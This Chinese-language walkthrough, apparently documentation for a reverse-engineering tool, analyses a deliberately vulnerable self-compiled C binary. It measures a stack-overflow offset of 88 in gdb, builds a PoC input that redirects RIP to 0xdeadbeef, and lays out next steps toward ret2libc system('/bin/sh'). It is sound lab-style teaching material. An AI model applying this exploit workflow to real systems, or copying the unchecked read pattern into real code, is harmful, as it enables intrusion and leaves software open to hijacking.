# Walkthrough：从逆向到可交接的栈溢出能力（`./notes` → `capability`）

样本按下面这条命令编出来（本 walkthrough 的每个数字都来自它的真实运行）：

```bash
cat > notes.c <<'EOF'
#include <unistd.h>
int main(void){ char buf[64]; read(0, buf, 512); return 0; }
EOF
gcc -fno-stack-protector -no-pie -o notes notes.c     # gcc 15.2.0 / Debian
```

目标：判断这个样本有什么原语、偏移多少、交接口径是什么。注意源码里 `buf[64]`，**最后实测的偏移是 88 而不是 72** —— 这正是本 Skill 存在的理由。

## 1. `handoff-prep`：先拿结构事实，别先开反编译

```bash
python3 scripts/helper.py handoff-prep ./notes --json > artifacts/handoff.json
```

```json
{"arch": "x86-64", "bits": 64, "endian": "little", "elf_class": "ELF64",
 "type": "EXEC", "pie": false, "entry": "0x401040", "imagebase": "0x400000",
 "interp": "/lib64/ld-linux-x86-64.so.2", "needed": ["libc.so.6"],
 "protections": {"nx": true, "pie": false, "canary": false, "relro": "partial",
   "fortify": false, "got_writable": true, "got_addr": "0x403fe8",
   "evidence": ["PT_GNU_STACK flags=RW- → 栈不可执行（NX 生效）",
                "PT_GNU_RELRO 无 BIND_NOW → partial RELRO（.got.plt 仍可写）",
                "e_type=EXEC → 地址固定",
                "无 __stack_chk_fail/__stack_chk_guard 符号 → 未开栈保护（溢出直接到返回地址）"]},
 "imports": {"dynsym_count": 3, "plt": {"count": 1},
   "dangers": [{"symbol": "read", "category": "stack", "und": true,
                "plt_index": 0, "plt": "0x401030", "got": "0x404000"}]},
 "seccomp": {"verdict": "absent"}}
```

三条结论直接写进交接单：**NX=on（栈不可执行）→ 只能 ROP**；**PIE=off + partial RELRO → `.got.plt@0x403fe8` 可写，地址写死**；**无 canary → 溢出直达返回地址，不必先泄露**。`read@plt=0x401030` 与 `read` 的 `plt_index=0` 由 `.rela.plt` 顺序算出，`objdump -d -j .plt ./notes` 可见 `401030 <read@plt>`，两边对上。

复核实测：`readelf -W -l ./notes | grep GNU_STACK` 给 `RW`（无 `E`），`readelf -W -r ./notes` 的 `.rela.plt` 只有一条 `R_X86_64_JUMP_SLOT read`，与 `plt_index=0` 一致。

## 2. re-mcp 读关键函数：把四段链钉在地址上

```python
get_metadata()                    # imagebase 0x400000；ET_EXEC → 地址可写死
get_entry_points()                # 0x401040 → __libc_start_main(main)
decompile_function(0x401126)      # main：char v4[64]; read(0, v4, 512)
get_xrefs_to(0x401030)            # [0x40113f]：全二进制唯一的 read 调用点
disassemble_function(0x401126)
```

```
401126: push   %rbp
401127: mov    %rsp,%rbp
40112a: sub    $0x50,%rsp        ; 帧 0x50，不是 0x40
40112e: lea    -0x50(%rbp),%rax  ; ③ 拷贝点：buf = rbp-0x50
401132: mov    $0x200,%edx       ; ② 长度：常量 512
401137: mov    %rax,%rsi
40113a: mov    $0x0,%edi         ; ① 输入源：fd 0
40113f: call   401030 <read@plt>
401144: mov    %rax,-0x8(%rbp)
401148: mov    $0x0,%eax
40114d: leave
40114e: ret
```

| 段 | 地址 | 表达式 |
| --- | --- | --- |
| ① 输入源 | `0x40113f` | `read(0, …)`，`read@plt=0x401030` |
| ② 长度 | `0x401132` | `edx=0x200`（512），比 `buf` 的 0x50 大 0x1b0 |
| ③ 拷贝点 | `0x40112e` | `buf = rbp-0x50`（80 字节到 saved rbp） |
| ④ 覆盖目标 | `0x40114d`/`0x40114e` | saved rbp = `buf+0x50`，return addr = `buf+0x58` |

到这一步，**理论上**偏移是 `0x50+8 = 88`。但"理论上"和"实测"是两件事 —— 下一节用工具说话。

## 3. `cyclic` 实测：偏移只认工具输出

```bash
python3 scripts/helper.py gen-crash --arch x86_64 --offset 200 --raw --out pattern.bin   # 208 字节
gdb -q -batch -ex 'run < pattern.bin' -ex 'info registers rip rsp rbp' -ex 'x/8gx $rsp' ./notes
```

```
Program received signal SIGSEGV, Segmentation fault.
0x000000000040114e in main ()
rip            0x40114e            0x40114e <main+40>
rsp            0x7fffffffdf38
rbp            0x6161617661616175  0x6161617661616175
0x7fffffffdf38: 0x6161617861616177  0x6261617a61616179
```

关键判读：**`$pc` 还停在 `ret` 上**（0x40114e），并没有变成 pattern 值。原因是 offset 80 的 saved rbp 被踩成了 `0x6161617661616175`（pattern 字节），`leave` 先把它装进 `rsp`，`ret` 再从 `[rsp]` 取到一个非规范地址 → 触发 #GP，#GP 不更新 `RIP`。所以这里**不能**用 `cyclic -l $pc`，要拿 `[rsp]` 里的值去反查：

```bash
gdb -q -batch -ex 'run < pattern.bin' -ex 'p/x *(unsigned long*)$rsp' -ex 'cyclic -l 0x6161617861616177' ./notes
```

```
$1 = 0x6161617861616177
Finding cyclic pattern of 4 bytes: b'waaa' (hex: 0x77616161)
Found at offset 88
```

**实测 88**，与 §2 的 `0x50+8` 吻合，但吻合是复核结果，不是来源。换台机器/换个 `-O` 就会漂，所以每次都实测。

## 4. 最小 PoC：三次崩点一致才算数

```bash
python3 scripts/helper.py gen-crash --arch x86_64 --offset 88 --raw --out poc88.bin   # 96 字节
gdb -q -batch -ex 'run < poc88.bin' -ex 'printf "pc=%p rsp=%p\n", $pc, $rsp' ./notes   # 跑三次
```

```
--- run #1 ---  Program received signal SIGSEGV, Segmentation fault.
                pc=0xdeadbeef rsp=0x7fffffffdf20 rbp=0x6161617661616175
--- run #2 ---  pc=0xdeadbeef rsp=0x7fffffffdf20 rbp=0x6161617661616175
--- run #3 ---  pc=0xdeadbeef rsp=0x7fffffffdf20 rbp=0x6161617661616175
```

`0xdeadbeef` 写成 8 字节 `ef be ad de 00 00 00 00` 是**规范地址**，`ret` 过去触发 #PF，`RIP` 直接等于 `0xdeadbeef`（若用 `0xdeadbeefdeadbeef` 这种非规范值，`$pc` 会停回 `ret`，只能看 `[rsp]` —— 这里刻意选了前者，让"崩点可控"可 grep）。三次同值 = 偏移稳定，交接成立。

## 5. `gen-gdb`：把复现固化成脚本

```bash
python3 scripts/helper.py gen-gdb --bin ./notes --offset 88 --poc ./poc88.bin --out t.gdb
gdb -q -nx -batch -x t.gdb ./notes < /dev/null
```

`-nx` 故意不加载 pwndbg，验证脚本自身的降级路径：

```
#0  0x00000000deadbeef in ?? ()
0x7fffffffdf20: 0x00007ffff7fc7000  0x0000000000401126
[gen-gdb] x/8i $pc -> Cannot access memory at address 0xdeadbeef
[gen-gdb] cyclic -l $pc 不可用（pwndbg/gef 未加载）: Undefined command: "cyclic".  Try "help".
[gen-gdb] $pc 低32位 = 0xdeadbeef -> python: pattern.index(p32(0xdeadbeef))
```

没有 pwndbg 也能跑完，只降级不报错；装上 pwndbg 后同一个脚本走 `cyclic -l` 分支。崩溃现场、`x/20gx $rsp`、`bt` 一次全出，交接时附上 `t.gdb.log` 即可复现。

## 6. 画布收敛：把"看懂"变成"能消费"

```python
canvas_upsert_node(node_id="fn_main_401126", title="main：一次 read 写 512 字节进 80 字节帧", kind="analysis",
    summary="char buf[64] 编译后落在 rbp-0x50；read(0,buf,0x200) 无长度校验，栈帧被整段覆盖。",
    parent_ids=["bin_notes_401000"], edge_label="calls",
    original_name="sub_401126", semantic_name="main_stack_overflow", address="0x401126",
    raw_pseudocode="char v4[64]; read(0, v4, 512u); return 0;",
    cleaned_code="char buf[0x50]; read(0, buf, 0x200);",
    raw_asm="48 8D 45 B0   lea rax, [rbp-0x50]",
    extracted_data=[{"label": "frame", "value": "0x50"},
                    {"label": "buf", "value": "rbp-0x50", "note": "80 字节到 saved rbp"}],
    evidence_path="artifacts/handoff.json")

canvas_upsert_node(node_id="sink_read_40113f", title="sink：read(0, rbp-0x50, 0x200)", kind="analysis",
    summary="唯一 read 调用点；长度是常量 512，比缓冲 80 大 0x1b0，直接构成栈溢出。",
    parent_ids=["fn_main_401126"], edge_label="leads_to",
    original_name="read@plt", semantic_name="stack_overflow_sink", address="0x40113f",
    raw_asm="BA 00 02 00 00   mov edx, 0x200",
    extracted_data=[{"label": "fd", "value": "0"}, {"label": "len", "value": "0x200 @0x401132"},
                    {"label": "plt", "value": "0x401030", "note": "plt_index=0"}],
    evidence_path="artifacts/handoff.json")

canvas_upsert_node(node_id="cap_stack_ovf_88", title="能力：栈溢出 → 可控 RIP @offset 88", kind="capability",
    summary="NX=on/PIE=off/Canary=off/partial RELRO；offset_ret=88 实测，偏移稳定，最小输入 96 字节崩在 pc=0xdeadbeef。",
    parent_ids=["sink_read_40113f"], edge_label="unlocks",
    original_name="sub_401126", semantic_name="stack_ovf_to_rip", address="0x40113f",
    extracted_data=[{"label": "offset_ret", "value": "88", "note": "cyclic -l 0x6161617861616177"},
                    {"label": "offset_rbp", "value": "80"},
                    {"label": "min_input", "value": "poc88.bin 96B", "note": "88 填充 + 8B 标记"},
                    {"label": "prot", "value": "NX=on PIE=off Canary=off RELRO=partial"},
                    {"label": "got_writable", "value": "0x403fe8"},
                    {"label": "libc", "value": "GLIBC_2.39（本地，远端待取）"},
                    {"label": "gadget_gap", "value": "仅导入 read；无 puts/write → 需 ret2csu 或二次 read 到 .bss"},
                    {"label": "next", "value": "ret2plt(read→.bss) → leave;ret 栈迁移 → ret2libc system"}],
    evidence_path="artifacts/crash_run1.log")

canvas_upsert_node(node_id="find_sigsegv_deadbeef", title="崩点：三次 pc=0xdeadbeef（复现稳定）", kind="finding",
    summary="三次运行 $pc 同为 0xdeadbeef、$rsp 同为 0x7fffffffdf20；偏移 88 命中 return address 已验真。",
    parent_ids=["cap_stack_ovf_88"], edge_label="verifies",
    address="0xdeadbeef",
    extracted_data=[{"label": "signal", "value": "SIGSEGV"},
                    {"label": "runs", "value": "3/3 一致"},
                    {"label": "rsp", "value": "0x7fffffffdf20"}],
    evidence_path="artifacts/crash_run1.log")

canvas_group_nodes(group_id="grp_handoff_notes", title="交接包：notes（栈溢出 → 可控 RIP）",
    summary="四段链 + 保护面 + 偏移实测 + 三次崩点一致；pwn 侧直接消费 cap_stack_ovf_88。",
    member_ids=["fn_main_401126", "sink_read_40113f", "cap_stack_ovf_88", "find_sigsegv_deadbeef"],
    parent_ids=["bin_notes_401000"], collapsed_default=True)
```

主链：`bin_notes_401000 →(calls) fn_main_401126 →(leads_to) sink_read_40113f →(unlocks) cap_stack_ovf_88 →(verifies) find_sigsegv_deadbeef`。`unlocks` 是交接专用边：左边 RE 结论，右边 pwn 可消费能力。

## 7. 交接单（pwn 侧拿到的就是这份）

| 项 | 值 |
| --- | --- |
| 原语 | 栈溢出（`read` 无长度校验） |
| 触发点 | `0x40113f`，`read@plt=0x401030` |
| 可控偏移 | `offset_ret=88`（`offset_rbp=80`），`cyclic -l` 实测，三次一致 |
| 保护面 | NX=on / PIE=off / Canary=off / RELRO=partial / FORTIFY=off |
| 可写落点 | `.got.plt@0x403fe8`；`.bss` 段需 `readelf -S` 取址（交接时补） |
| 最小输入 | `poc88.bin`：`cyclic(88) + p64(0xdeadbeef)`，96 字节 |
| 崩点 | `$pc=0xdeadbeef`、`$rsp=0x7fffffffdf20`（三次同值） |
| libc | 本地 `GLIBC_2.39`；远端未取 → one_gadget 暂缓 |
| gadget 缺口 | 只导入 `read`，没有 `puts/write`：泄露要先 ret2csu 调 `read(0,.bss,n)` 落第二段，再 `leave;ret` 迁移 |
| 下一步 | ① `ropgadget --binary ./notes \| grep -E 'pop rdi\|pop rsi\|pop rdx\|leave\|syscall'` 清点 ② ret2plt stage2 ③ ret2libc `system('/bin/sh')` |

## 8. 复盘

| 阶段 | 关键动作 | 实测证据 | 坑（如果重来会怎么改） |
| --- | --- | --- | --- |
| 保护面 | `handoff-prep --json` + `readelf` 复核 | `NX=on PIE=off Canary=off RELRO=partial`、`read@plt=0x401030` | 只看 `checksec` 的缩写会漏掉 `BIND_NOW` 的来源，必须看 `DT_FLAGS_1` |
| 四段链 | `get_xrefs_to(0x401030)` → 唯一调用点 `0x40113f` | `mov edx,0x200 @0x401132`、`buf=rbp-0x50` | 一开始把 `sub rsp,0x50` 当"帧 0x40"读，差点少算 16 字节 |
| 偏移 | `gen-crash --raw` 出 pattern → gdb | `cyclic -l 0x6161617861616177` → `Found at offset 88` | 第一版直接 `cyclic -l $pc` 得到"Pattern contains characters not present"：崩在 `ret` 上时 `$pc` 不变 |
| PoC | `gen-crash --offset 88 --raw` | 三次 `pc=0xdeadbeef`、`rsp=0x7fffffffdf20` | 标记若用 `0xdeadbeefdeadbeef`（非规范）→ #GP，`$pc` 停在 `ret`，验证得改看 `[rsp]` |
| 复现 | `gen-gdb --offset 88` + `-nx` 跑 | 脚本无 pwndbg 也跑完，只打降级提示 | 忘加 `python` 守卫时 `cyclic` 未定义会中断整个脚本 |
| 交接 | `capability(unlocks)` + `finding(verifies)` | 六要素齐全，gadget 缺口显式写出 | 第一版只写"有栈溢出"，被追问"偏移多少、崩点在哪、缺什么 gadget"才补齐 |
